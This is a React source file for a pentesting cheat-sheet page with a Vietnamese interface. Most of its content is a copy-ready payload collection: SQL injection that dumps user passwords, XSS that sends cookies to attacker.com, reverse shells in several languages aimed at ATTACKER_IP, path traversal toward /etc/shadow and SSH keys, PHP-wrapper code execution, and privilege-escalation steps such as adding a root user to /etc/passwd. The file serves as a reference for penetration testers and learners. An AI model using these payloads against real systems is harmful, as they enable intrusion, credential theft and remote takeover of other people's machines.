import { useState } from "react";
import { FileText, Copy, Check, Search } from "lucide-react";
import type { PageType } from "../App";
import { IconMapper } from "../components/IconMapper";

interface Props {
  navigate: (page: PageType) => void;
}

interface CheatSheet {
  category: string;
  icon: string;
  items: { title: string; content: string }[];
}

const cheatSheets: CheatSheet[] = [
  {
    category: "SQL Injection Payloads",
    icon: "Database",
    items: [
      {
        title: "Authentication Bypass",
        content: `' OR '1'='1' --
' OR '1'='1' /*
' OR 1=1 --
admin' --
admin' #
' OR 'x'='x
') OR ('1'='1
' OR ''='
1' OR '1'='1
' UNION SELECT 1,1,1 --`,
      },
      {
        title: "UNION-Based",
        content: `' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--
' UNION SELECT NULL,NULL,NULL--
' UNION SELECT 1,2,3--
' UNION SELECT username,password,NULL FROM users--
' UNION SELECT table_name,NULL,NULL FROM information_schema.tables--
' UNION SELECT column_name,NULL,NULL FROM information_schema.columns WHERE table_name='users'--`,
      },
      {
        title: "Error-Based",
        content: `' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--
' AND extractvalue(1,concat(0x7e,(SELECT version())))--
' AND updatexml(1,concat(0x7e,(SELECT user())),1)--`,
      },
      {
        title: "Time-Based Blind",
        content: `' OR SLEEP(5)--
' OR IF(1=1, SLEEP(5), 0)--
'; WAITFOR DELAY '0:0:5'--
' OR pg_sleep(5)--
' AND BENCHMARK(5000000,MD5('test'))--`,
      },
      {
        title: "WAF Bypass",
        content: `# Space bypass
'/**/OR/**/1=1--
'+OR+1=1--
'%09OR%091=1--

# Keyword bypass
'UNION ALL SELECT
'uNiOn SeLeCt
'UN/**/ION SE/**/LECT

# Quote bypass
CHAR(39) -- single quote in MySQL
CHR(39) -- single quote in Oracle/PostgreSQL`,
      },
    ],
  },
  {
    category: "XSS Payloads",
    icon: "FileText",
    items: [
      {
        title: "Basic XSS",
        content: `<script>alert('XSS')</script>
<script>alert(document.cookie)</script>
<img src=x onerror="alert('XSS')">
<svg onload="alert('XSS')">
<body onload="alert('XSS')">
<input autofocus onfocus="alert('XSS')">
<marquee onstart="alert('XSS')">
<video src=x onerror="alert('XSS')">
<details open ontoggle="alert('XSS')">`,
      },
      {
        title: "Cookie Stealing",
        content: `<script>
new Image().src="http://attacker.com/steal?c="+document.cookie;
</script>

<script>
fetch('http://attacker.com/steal?c='+document.cookie);
</script>

<img src=x onerror="fetch('http://attacker.com/steal?c='+document.cookie)">`,
      },
      {
        title: "Filter Bypass",
        content: `# Case variation
<ScRiPt>alert('XSS')</ScRiPt>

# Without parentheses
<script>alert\`XSS\`</script>

# HTML encoding
&#60;script&#62;alert('XSS')&#60;/script&#62;

# Event handlers
<img src=x onerror=alert(1)>
<svg/onload=alert(1)>
<body/onload=alert(1)>

# JavaScript URI
<a href="javascript:alert(1)">Click</a>

# Data URI
<object data="data:text/html,<script>alert(1)</script>">`,
      },
      {
        title: "DOM-Based XSS",
        content: `# Common sinks
document.write()
document.innerHTML
eval()
setTimeout()
setInterval()
location.href
location.hash

# Payload via URL hash
http://target.com/page#<img src=x onerror=alert(1)>

# Payload via URL parameter
http://target.com/page?name=<script>alert(1)</script>`,
      },
    ],
  },
  {
    category: "Command Injection",
    icon: "Terminal",
    items: [
      {
        title: "Command Separators",
        content: `; ls
&& ls
|| ls
| ls
\`ls\`
$(ls)
%0a ls
%0d ls
\n ls`,
      },
      {
        title: "Reverse Shells",
        content: `# Bash
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1

# Python
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/bash")'

# Netcat
nc -e /bin/sh ATTACKER_IP 4444
nc -c /bin/sh ATTACKER_IP 4444
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ATTACKER_IP 4444 >/tmp/f

# PHP
php -r '$sock=fsockopen("ATTACKER_IP",4444);exec("/bin/sh -i <&3 >&3 2>&3");'

# Perl
perl -e 'use Socket;$i="ATTACKER_IP";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'

# PowerShell
powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("ATTACKER_IP",4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2  = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`,
      },
      {
        title: "Shell Upgrade",
        content: `# Python PTY
python3 -c 'import pty;pty.spawn("/bin/bash")'

# Script
script /dev/null -c bash

# STTY
# Background shell: Ctrl+Z
stty raw -echo; fg
export TERM=xterm
stty rows 40 columns 160

# Socat
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:ATTACKER_IP:4444`,
      },
    ],
  },
  {
    category: "LFI/Path Traversal",
    icon: "Folder",
    items: [
      {
        title: "Basic Traversal",
        content: `../../../etc/passwd
....//....//....//etc/passwd
..%2f..%2f..%2fetc%2fpasswd
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
..%252f..%252f..%252fetc%252fpasswd  (double encoding)
..\\..\\..\\etc\\passwd  (Windows)`,
      },
      {
        title: "Interesting Linux Files",
        content: `/etc/passwd
/etc/shadow
/etc/hosts
/etc/hostname
/etc/network/interfaces
/proc/version
/proc/self/environ
/proc/self/cmdline
/proc/self/status
/var/log/auth.log
/var/log/apache2/access.log
/var/log/apache2/error.log
/var/log/nginx/access.log
/home/USER/.ssh/id_rsa
/home/USER/.ssh/authorized_keys
/home/USER/.bash_history
/root/.bash_history
/var/www/html/wp-config.php
/var/www/html/.env`,
      },
      {
        title: "PHP Wrappers",
        content: `# Base64 encode source code
php://filter/convert.base64-encode/resource=config.php

# Execute PHP from POST data
php://input
POST DATA: <?php system('id'); ?>

# Data URI
data://text/plain,<?php system('id'); ?>
data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOyA/Pg==

# Expect (if available)
expect://id`,
      },
    ],
  },
  {
    category: "Nmap Quick Reference",
    icon: "Search",
    items: [
      {
        title: "Scan Types",
        content: `# Quick scan
nmap -sV -sC target.com

# Full port scan
nmap -p- -T4 target.com

# UDP scan
nmap -sU --top-ports 100 target.com

# Aggressive scan
nmap -A -T4 target.com

# Stealth scan
nmap -sS -T2 target.com

# Vulnerability scan
nmap --script=vuln target.com

# Specific scripts
nmap --script=http-enum,http-headers target.com

# Subnet scan
nmap -sn 192.168.1.0/24

# Service version
nmap -sV --version-intensity 5 target.com`,
      },
      {
        title: "Useful NSE Scripts",
        content: `# HTTP
nmap --script=http-enum target
nmap --script=http-headers target
nmap --script=http-methods target
nmap --script=http-sql-injection target
nmap --script=http-vuln-* target

# SMB
nmap --script=smb-enum-shares target
nmap --script=smb-vuln-* target

# SSL
nmap --script=ssl-heartbleed target
nmap --script=ssl-enum-ciphers target

# DNS
nmap --script=dns-brute target
nmap --script=dns-zone-transfer target`,
      },
    ],
  },
  {
    category: "Privilege Escalation",
    icon: "Rocket",
    items: [
      {
        title: "Linux Enumeration",
        content: `# System info
uname -a
cat /etc/os-release
cat /proc/version

# Current user
id
whoami
sudo -l

# SUID binaries
find / -perm -4000 -type f 2>/dev/null

# World-writable files
find / -writable -type f 2>/dev/null

# Cron jobs
crontab -l
ls -la /etc/cron*
cat /etc/crontab

# Running processes
ps aux
ps aux | grep root

# Network
netstat -tulnp
ss -tulnp

# Capabilities
getcap -r / 2>/dev/null

# Kernel exploits
# Check kernel version then search exploit-db`,
      },
      {
        title: "Common PrivEsc Vectors",
        content: `# SUID exploitation
# Check GTFOBins for SUID binaries

# Sudo misconfiguration
sudo -l
# If (ALL) NOPASSWD: /usr/bin/vim
sudo vim -c '!sh'

# Cron job exploitation
# If writable script in cron
echo 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1' >> /path/to/cron/script.sh

# Writable /etc/passwd
openssl passwd -1 -salt hacker password123
echo 'hacker:HASH:0:0::/root:/bin/bash' >> /etc/passwd

# PATH hijacking
echo '/bin/bash' > /tmp/service
chmod +x /tmp/service
export PATH=/tmp:$PATH

# Docker breakout (if in docker group)
docker run -v /:/mnt --rm -it alpine chroot /mnt sh

# Capabilities
# If python has cap_setuid
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'`,
      },
    ],
  },
  {
    category: "Useful One-Liners",
    icon: "Zap",
    items: [
      {
        title: "File Transfer",
        content: `# Python HTTP server
python3 -m http.server 8000

# Download with wget
wget http://attacker:8000/file

# Download with curl
curl http://attacker:8000/file -o file

# Netcat file transfer
# Receiver: nc -lvnp 4444 > file
# Sender: nc attacker 4444 < file

# Base64 encoding (avoid detection)
# Encode: base64 file > encoded.txt
# Decode: base64 -d encoded.txt > file

# PowerShell download
powershell -c "(New-Object Net.WebClient).DownloadFile('http://attacker/file','C:\\temp\\file')"
powershell -c "Invoke-WebRequest http://attacker/file -OutFile C:\\temp\\file"`,
      },
      {
        title: "Useful Commands",
        content: `# Find files
find / -name "*.txt" 2>/dev/null
find / -name "*.conf" 2>/dev/null
find / -name "*.db" 2>/dev/null
find / -user root -writable 2>/dev/null

# Search file contents
grep -r "password" /var/www/ 2>/dev/null
grep -r "admin" /etc/ 2>/dev/null
grep -r "DB_PASSWORD" /var/www/ 2>/dev/null

# Hash cracking
# MD5: hashcat -m 0 hash.txt wordlist.txt
# SHA1: hashcat -m 100 hash.txt wordlist.txt
# SHA256: hashcat -m 1400 hash.txt wordlist.txt
# NTLM: hashcat -m 1000 hash.txt wordlist.txt
# bcrypt: hashcat -m 3200 hash.txt wordlist.txt

# Port forwarding with SSH
ssh -L 8080:internal:80 user@jumpbox
ssh -R 8080:localhost:80 user@attacker
ssh -D 9050 user@jumpbox  # SOCKS proxy`,
      },
    ],
  },
];

export function CheatSheetPage({ navigate }: Props) {
  void navigate;
  const [search, setSearch] = useState("");
  const [copiedId, setCopiedId] = useState<string | null>(null);
  const [selectedCategory, setSelectedCategory] = useState<string | null>(null);

  const handleCopy = (content: string, id: string) => {
    navigator.clipboard.writeText(content);
    setCopiedId(id);
    setTimeout(() => setCopiedId(null), 2000);
  };

  const filtered = cheatSheets.filter((cs) => {
    if (selectedCategory && cs.category !== selectedCategory) return false;
    if (!search) return true;
    const s = search.toLowerCase();
    return (
      cs.category.toLowerCase().includes(s) ||
      cs.items.some(
        (item) =>
          item.title.toLowerCase().includes(s) ||
          item.content.toLowerCase().includes(s)
      )
    );
  });

  return (
    <div className="p-4 sm:p-6 lg:p-8 space-y-4 sm:space-y-6 pb-20 lg:pb-8">
      <div className="flex flex-col sm:flex-row items-start sm:items-center gap-3 mb-2">
        <div className="w-10 h-10 rounded-xl bg-gradient-to-br from-green-500 to-emerald-600 flex items-center justify-center shrink-0">
          <FileText size={20} className="text-white" />
        </div>
        <div>
          <h1 className="text-xl sm:text-2xl font-bold text-white">
            Cheat Sheets
          </h1>
          <p className="text-xs sm:text-sm text-gray-400">
            Quick reference cho pentesting
          </p>
        </div>
      </div>

      {/* Search */}
      <div className="relative">
        <Search
          size={16}
          className="absolute left-3 top-1/2 -translate-y-1/2 text-gray-500"
        />
        <input
          type="text"
          value={search}
          onChange={(e) => setSearch(e.target.value)}
          placeholder="Tìm kiếm payload, command..."
          className="w-full pl-10 pr-4 py-3 bg-[#111827] border border-gray-800/50 rounded-xl text-sm text-gray-200 placeholder-gray-500 focus:outline-none focus:border-green-500/50"
        />
      </div>

      {/* Category Filter */}
      <div className="flex flex-wrap gap-2">
        <button
          onClick={() => setSelectedCategory(null)}
          className={`px-3 py-1.5 rounded-lg text-xs font-medium transition-all ${
            !selectedCategory
              ? "bg-green-500/15 text-green-400 border border-green-500/30"
              : "bg-gray-800/50 text-gray-400 border border-gray-700"
          }`}
        >
          Tất cả
        </button>
        {cheatSheets.map((cs) => (
          <button
            key={cs.category}
            onClick={() =>
              setSelectedCategory(
                selectedCategory === cs.category ? null : cs.category
              )
            }
            className={`px-3 py-1.5 rounded-lg text-xs font-medium transition-all ${
              selectedCategory === cs.category
                ? "bg-green-500/15 text-green-400 border border-green-500/30"
                : "bg-gray-800/50 text-gray-400 border border-gray-700"
            }`}
          >
            <span className="flex items-center gap-1">
              <IconMapper name={cs.icon} size={16} /> {cs.category}
            </span>
          </button>
        ))}
      </div>

      {/* Cheat Sheet Cards */}
      <div className="space-y-6">
        {filtered.map((cs) => (
          <div key={cs.category}>
            <h2 className="flex items-center gap-2 text-lg font-bold text-white mb-4">
              <IconMapper name={cs.icon} size={24} className="text-green-400" />{" "}
              {cs.category}
            </h2>
            <div className="grid grid-cols-1 lg:grid-cols-2 gap-4">
              {cs.items.map((item, idx) => {
                const itemId = `${cs.category}-${idx}`;
                return (
                  <div
                    key={idx}
                    className="bg-[#111827] border border-gray-800/50 rounded-xl overflow-hidden"
                  >
                    <div className="flex items-center justify-between px-4 py-2.5 bg-gray-800/30 border-b border-gray-800/50">
                      <h3 className="text-sm font-semibold text-gray-200">
                        {item.title}
                      </h3>
                      <button
                        onClick={() => handleCopy(item.content, itemId)}
                        className="p-1.5 rounded-lg hover:bg-gray-700/50 transition-colors"
                        title="Copy"
                      >
                        {copiedId === itemId ? (
                          <Check size={14} className="text-green-400" />
                        ) : (
                          <Copy size={14} className="text-gray-500" />
                        )}
                      </button>
                    </div>
                    <pre className="p-4 overflow-x-auto text-xs text-gray-300 font-mono leading-relaxed max-h-64 overflow-y-auto">
                      {item.content}
                    </pre>
                  </div>
                );
              })}
            </div>
          </div>
        ))}
      </div>

      {filtered.length === 0 && (
        <div className="text-center py-12 text-gray-500">
          <FileText size={32} className="mx-auto mb-3 opacity-50" />
          <p>Không tìm thấy kết quả phù hợp.</p>
        </div>
      )}
    </div>
  );
}
